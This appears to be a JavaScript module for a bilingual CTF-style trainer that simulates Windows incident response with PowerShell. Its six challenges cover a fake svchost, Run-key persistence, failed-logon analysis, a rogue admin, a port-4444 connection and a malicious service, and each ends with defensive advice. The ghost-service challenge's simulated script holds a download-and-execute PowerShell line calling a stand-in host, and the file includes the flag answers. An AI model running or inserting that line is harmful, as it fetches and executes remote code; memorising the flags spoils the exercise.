(function (A) {
'use strict';
// G · Windows: respuesta a incidentes en el equipo FARO7 (BEACON7 en inglés) con PowerShell.
// Usa el Windows simulado de js/ps. Todo es simulado.
const RUN = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
const FALLOS = "Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625}";
const SERVICIOS = "Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045}";
const AYUDANTE = 'C:\\ProgramData\\PrintHelper\\helper.ps1';

function reto(id, puntos, idioma, textos, equipo, bandera, ordenes, comandos) {
  const [titulo, nix, pistas, hecho, defensa] = textos;
  return { id, categoria: 'G', puntos, windows: true, titulo, nix, equipo: { admin: true, ...equipo }, fs: {}, sitios: {}, sudo: {},
    pistas, bandera, solucion: [...ordenes, (idioma === 'es' ? 'enviar ' : 'submit ') + bandera],
    chuleta: CHULETA[idioma], cierre: { hecho, defensa, comandos } };
}
const CHULETA = {
  es: [['Get-Process', 'Get-Process | Sort-Object CPU -Descending'], ['Get-ItemProperty', 'Get-ItemProperty ' + RUN],
    ['Get-WinEvent', FALLOS], ['Group-Object', '... | Group-Object { $_.Properties[19].Value }'],
    ['Get-LocalGroupMember', 'Get-LocalGroupMember Administradores'], ['Get-NetTCPConnection', 'Get-NetTCPConnection -State Established'],
    ['Select-Object', '... | Select-Object Name, Path'], ['Format-List', '... | Format-List TimeCreated, Message'], ['Get-Content', 'Get-Content C:\\ruta\\archivo.txt'], ['enviar', 'enviar FLAG{...}']],
  en: [['Get-Process', 'Get-Process | Sort-Object CPU -Descending'], ['Get-ItemProperty', 'Get-ItemProperty ' + RUN],
    ['Get-WinEvent', FALLOS], ['Group-Object', '... | Group-Object { $_.Properties[19].Value }'],
    ['Get-LocalGroupMember', 'Get-LocalGroupMember Administrators'], ['Get-NetTCPConnection', 'Get-NetTCPConnection -State Established'],
    ['Select-Object', '... | Select-Object Name, Path'], ['Format-List', '... | Format-List TimeCreated, Message'], ['Get-Content', 'Get-Content C:\\path\\file.txt'], ['submit', 'submit FLAG{...}']]
};
const casa = idioma => 'C:\\Users\\' + (idioma === 'en' ? 'apprentice' : 'aprendiz');

function g1(idioma, textos) {
  const equipo = { procesos: [{ nombre: 'svch0st', id: 4120, handles: 402, npm: 21, pm: 1843200, ws: 1902112, cpu: 8812.5,
    ruta: 'C:\\Users\\Public\\svch0st.exe' }] };
  return reto('G1', 200, idioma, textos, equipo, 'FLAG{svch0st}',
    ['Get-Process | Sort-Object CPU -Descending | Select-Object -First 3', 'Get-Process -Id 4120 | Select-Object Name, Path'],
    ['Get-Process', 'Sort-Object', 'Select-Object']);
}
function g2(idioma, textos, valor) {
  const equipo = { registro: { [RUN]: { [valor]: casa(idioma) + '\\AppData\\Local\\Temp\\wdupd.exe -silent' } } };
  return reto('G2', 200, idioma, textos, equipo, 'FLAG{' + valor + '}', ['Get-ItemProperty ' + RUN], ['Get-ItemProperty']);
}
function g3(idioma, textos, cuentas) {
  const [admin, yo] = cuentas;
  const fallo = (hora, cuenta, ip) => ({ id: 4625, hora, cuenta, ip, tipo: 3 });
  const atacante = '203.0.113.66';
  const eventos = [fallo('01:58:12', yo, '192.168.1.20'), { id: 4624, hora: '01:58:30', cuenta: yo, ip: '192.168.1.20', tipo: 3 },
    fallo('02:20:01', admin, '198.51.100.7'), fallo('02:20:09', admin, '198.51.100.7'),
    ...['02:31:07', '02:31:12', '02:31:18', '02:31:25', '02:31:31', '02:31:40'].map(h => fallo(h, admin, atacante))];
  return reto('G3', 200, idioma, textos, { eventos }, 'FLAG{' + atacante + '}',
    [FALLOS + ' | Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending | Select-Object Count, Name'],
    ['Get-WinEvent', 'Group-Object', 'Sort-Object']);
}
function g4(idioma, textos, intruso, nota, lista) {
  const [admins, usuarios] = idioma === 'en' ? ['Administrators', 'Users'] : ['Administradores', 'Usuarios'];
  const equipo = { usuarios: [{ nombre: 'marta', grupos: [usuarios] }, { nombre: intruso, grupos: [admins] }],
    archivos: { [nota]: lista } };
  return reto('G4', 300, idioma, textos, equipo, 'FLAG{' + intruso + '}',
    ['Get-Content ' + nota, 'Get-LocalGroupMember ' + admins], ['Get-Content', 'Get-LocalGroupMember']);
}
function g5(idioma, textos) {
  const ruta = casa(idioma) + '\\AppData\\Roaming\\OneDriveSync.exe';
  const equipo = { procesos: [{ nombre: 'OneDriveSync', id: 5120, handles: 288, npm: 16, pm: 18432, ws: 30720, cpu: 3.42, ruta }],
    conexiones: [{ local: '192.168.1.37', puertoLocal: 50240, remota: '198.51.100.23', puertoRemoto: 4444, estado: 'Established', pid: 5120 }] };
  return reto('G5', 300, idioma, textos, equipo, 'FLAG{OneDriveSync}',
    ['Get-NetTCPConnection -State Established | Select-Object RemoteAddress, RemotePort, OwningProcess', 'Get-Process -Id 5120 | Select-Object Name, Path'],
    ['Get-NetTCPConnection', 'Select-Object', 'Get-Process']);
}
function g6(idioma, textos, contenido, bandera) {
  const equipo = { eventos: [{ id: 7045, hora: '02:50:10', servicio: 'PrintHelper', ruta: AYUDANTE }],
    archivos: { [AYUDANTE]: contenido.replace('{bandera}', bandera) } };
  return reto('G6', 400, idioma, textos, equipo, bandera,
    [SERVICIOS + ' | Format-List TimeCreated, Message', 'Get-Content ' + AYUDANTE], ['Get-WinEvent', 'Format-List', 'Get-Content']);
}

const es = [
  g1('es', ['El proceso glotón', 'El equipo FARO7 va lentísimo y el ventilador no para. Un proceso se está comiendo el procesador. Entrega su nombre.',
    ['Get-Process enseña los procesos. La columna CPU(s) dice cuánto procesador ha gastado cada uno.',
      'Ordénalos de más a menos: Get-Process | Sort-Object CPU -Descending | Select-Object -First 3.'],
    'Encontraste un proceso que se hace pasar por svchost (con un cero en vez de la o) y se ejecuta desde C:\\Users\\Public.',
    'Los procesos de Windows viven en C:\\Windows\\System32. Desconfía de los nombres casi iguales y de los programas que se ejecutan desde Public, Temp o Downloads.']),
  g2('es', ['Arranque escondido', 'Algo se pone en marcha cada vez que inicias sesión. Entrega el nombre del valor del registro que arranca un programa desde la carpeta Temp.',
    ['Los programas que arrancan solos al iniciar sesión se apuntan en la clave Run del registro.',
      'Mírala con Get-ItemProperty ' + RUN + '. El nombre del valor va antes de los dos puntos.'],
    'Encontraste un programa escondido en Temp que se lanza cada vez que inicias sesión, con un nombre que imita a Defender.',
    'Revisa las claves Run de HKCU y HKLM tras un incidente. Autoruns, de Sysinternals, enseña de un vistazo todo lo que arranca solo.'],
    'WinDefendUpdate'),
  g3('es', ['Llamando a la puerta', 'Alguien ha probado contraseñas contra FARO7 esta noche. Entrega la dirección IP con más inicios de sesión fallidos.',
    ['Los inicios de sesión fallidos son el evento 4625 del registro Security: ' + FALLOS + '.',
      'La dirección de origen está en Properties[19]. Agrupa con Group-Object { $_.Properties[19].Value } y ordena por Count.'],
    'Contaste los fallos por dirección y encontraste a quien probaba contraseñas sin parar.',
    'Bloquea las cuentas tras varios fallos (directiva de bloqueo) y no dejes el Escritorio remoto abierto a Internet.'],
    ['Administrador', 'aprendiz']),
  g4('es', ['Un administrador de más', 'En el grupo Administradores hay alguien que no debería. La lista buena está en Desktop\\equipo.txt. Entrega el nombre de la cuenta que sobra.',
    ['Get-LocalGroupMember enseña quién está en un grupo. El de los que mandan es Administradores.',
      'Lee la lista con Get-Content Desktop\\equipo.txt y compárala con Get-LocalGroupMember Administradores.'],
    'Encontraste una cuenta con permisos de administrador que nadie había autorizado.',
    'Revisa a menudo el grupo Administradores. Desactiva primero las cuentas que nadie reconozca (así puedes investigar) y bórralas después.'],
    'mantenimiento', 'Desktop\\equipo.txt', 'ADMINISTRADORES AUTORIZADOS DE FARO7\n- Administrador (desactivada)\n- aprendiz\n'),
  g5('es', ['Llamada a casa', 'Hay una conexión abierta hacia el puerto 4444, el que usa por defecto Metasploit. Entrega el nombre del proceso que la abrió.',
    ['Get-NetTCPConnection -State Established enseña las conexiones abiertas. OwningProcess es el Id del proceso que la abrió.',
      'Saca la columna con Select-Object RemoteAddress, RemotePort, OwningProcess y busca ese Id con Get-Process -Id.'],
    'Relacionaste la conexión con el proceso que la abrió: un programa con nombre de OneDrive que se ejecuta desde AppData.',
    'Vigila las conexiones salientes a puertos raros y bloquéalas en el cortafuegos. Un nombre conocido no garantiza nada: mira siempre la ruta del programa.']),
  g6('es', ['El servicio fantasma', 'Esta noche se instaló un servicio nuevo. Averigua qué archivo ejecuta y lee la bandera que esconde dentro.',
    ['Cuando se instala un servicio, Windows apunta el evento 7045 en el registro System: ' + SERVICIOS + '.',
      'Con | Format-List TimeCreated, Message ves el mensaje entero, con la ruta del archivo. Léelo con Get-Content.'],
    'Seguiste el evento 7045 hasta el script que ejecuta el servicio nuevo.',
    'Vigila el evento 7045: instalar un servicio es una forma clásica de quedarse en un equipo. Ningún servicio legítimo ejecuta un .ps1 desde ProgramData.'],
    '# Mantenimiento de impresoras (no tocar)\n# {bandera}\n$web = New-Object Net.WebClient\n$web.DownloadString("http://198.51.100.23/p.ps1") | Invoke-Expression\n',
    'FLAG{s3rv1c10_f4nt4sm4_7c1e94b2d05a}')
];
const en = [
  g1('en', ['The greedy process', 'BEACON7 is very slow and the fan never stops. A process is eating the CPU. Submit its name.',
    ['Get-Process shows the processes. The CPU(s) column says how much processor time each one has used.',
      'Sort them from most to least: Get-Process | Sort-Object CPU -Descending | Select-Object -First 3.'],
    'You found a process posing as svchost (with a zero instead of the o) that runs from C:\\Users\\Public.',
    'Windows processes live in C:\\Windows\\System32. Be wary of names that are almost the same and of programs that run from Public, Temp or Downloads.']),
  g2('en', ['Hidden autostart', 'Something starts every time you sign in. Submit the name of the registry value that starts a program from the Temp folder.',
    ['Programs that start by themselves when you sign in are listed in the Run key of the registry.',
      'Read it with Get-ItemProperty ' + RUN + '. The value name comes before the colon.'],
    'You found a program hidden in Temp that runs every time you sign in, with a name that copies Defender.',
    'Check the Run keys in HKCU and HKLM after an incident. Autoruns, from Sysinternals, shows everything that starts by itself at a glance.'],
    'WinDefendUpdate'),
  g3('en', ['Knocking at the door', 'Someone tried passwords against BEACON7 tonight. Submit the IP address with the most failed logons.',
    ['Failed logons are event 4625 in the Security log: ' + FALLOS + '.',
      'The source address is in Properties[19]. Group with Group-Object { $_.Properties[19].Value } and sort by Count.'],
    'You counted the failures by address and found who kept trying passwords.',
    'Lock accounts after a few failures (account lockout policy) and do not leave Remote Desktop open to the Internet.'],
    ['Administrator', 'apprentice']),
  g4('en', ['One admin too many', 'Someone in the Administrators group should not be there. The good list is in Desktop\\team.txt. Submit the name of the extra account.',
    ['Get-LocalGroupMember shows who is in a group. The group in charge is Administrators.',
      'Read the list with Get-Content Desktop\\team.txt and compare it with Get-LocalGroupMember Administrators.'],
    'You found an account with administrator rights that nobody approved.',
    'Check the Administrators group often. Disable unknown accounts first (so you can investigate) and delete them later.'],
    'maintenance', 'Desktop\\team.txt', 'APPROVED BEACON7 ADMINISTRATORS\n- Administrator (disabled)\n- apprentice\n'),
  g5('en', ['Phoning home', 'There is an open connection to port 4444, the default port of Metasploit. Submit the name of the process that opened it.',
    ['Get-NetTCPConnection -State Established shows the open connections. OwningProcess is the Id of the process that opened it.',
      'Get that column with Select-Object RemoteAddress, RemotePort, OwningProcess and look up the Id with Get-Process -Id.'],
    'You linked the connection to the process that opened it: a program with a OneDrive name that runs from AppData.',
    'Watch outgoing connections to odd ports and block them in the firewall. A familiar name proves nothing: always check the program path.']),
  g6('en', ['The ghost service', 'A new service was installed tonight. Find out which file it runs and read the flag hidden inside.',
    ['When a service is installed, Windows writes event 7045 in the System log: ' + SERVICIOS + '.',
      'With | Format-List TimeCreated, Message you see the whole message, with the file path. Read the file with Get-Content.'],
    'You followed event 7045 to the script the new service runs.',
    'Watch event 7045: installing a service is a classic way to stay on a machine. No real service runs a .ps1 from ProgramData.'],
    '# Printer maintenance (do not touch)\n# {bandera}\n$web = New-Object Net.WebClient\n$web.DownloadString("http://198.51.100.23/p.ps1") | Invoke-Expression\n',
    'FLAG{gh0st_s3rv1c3_3fa82d6c91e7}')
];
A.registrar('G', { es, en });
})(globalThis.CR.Atalaya);
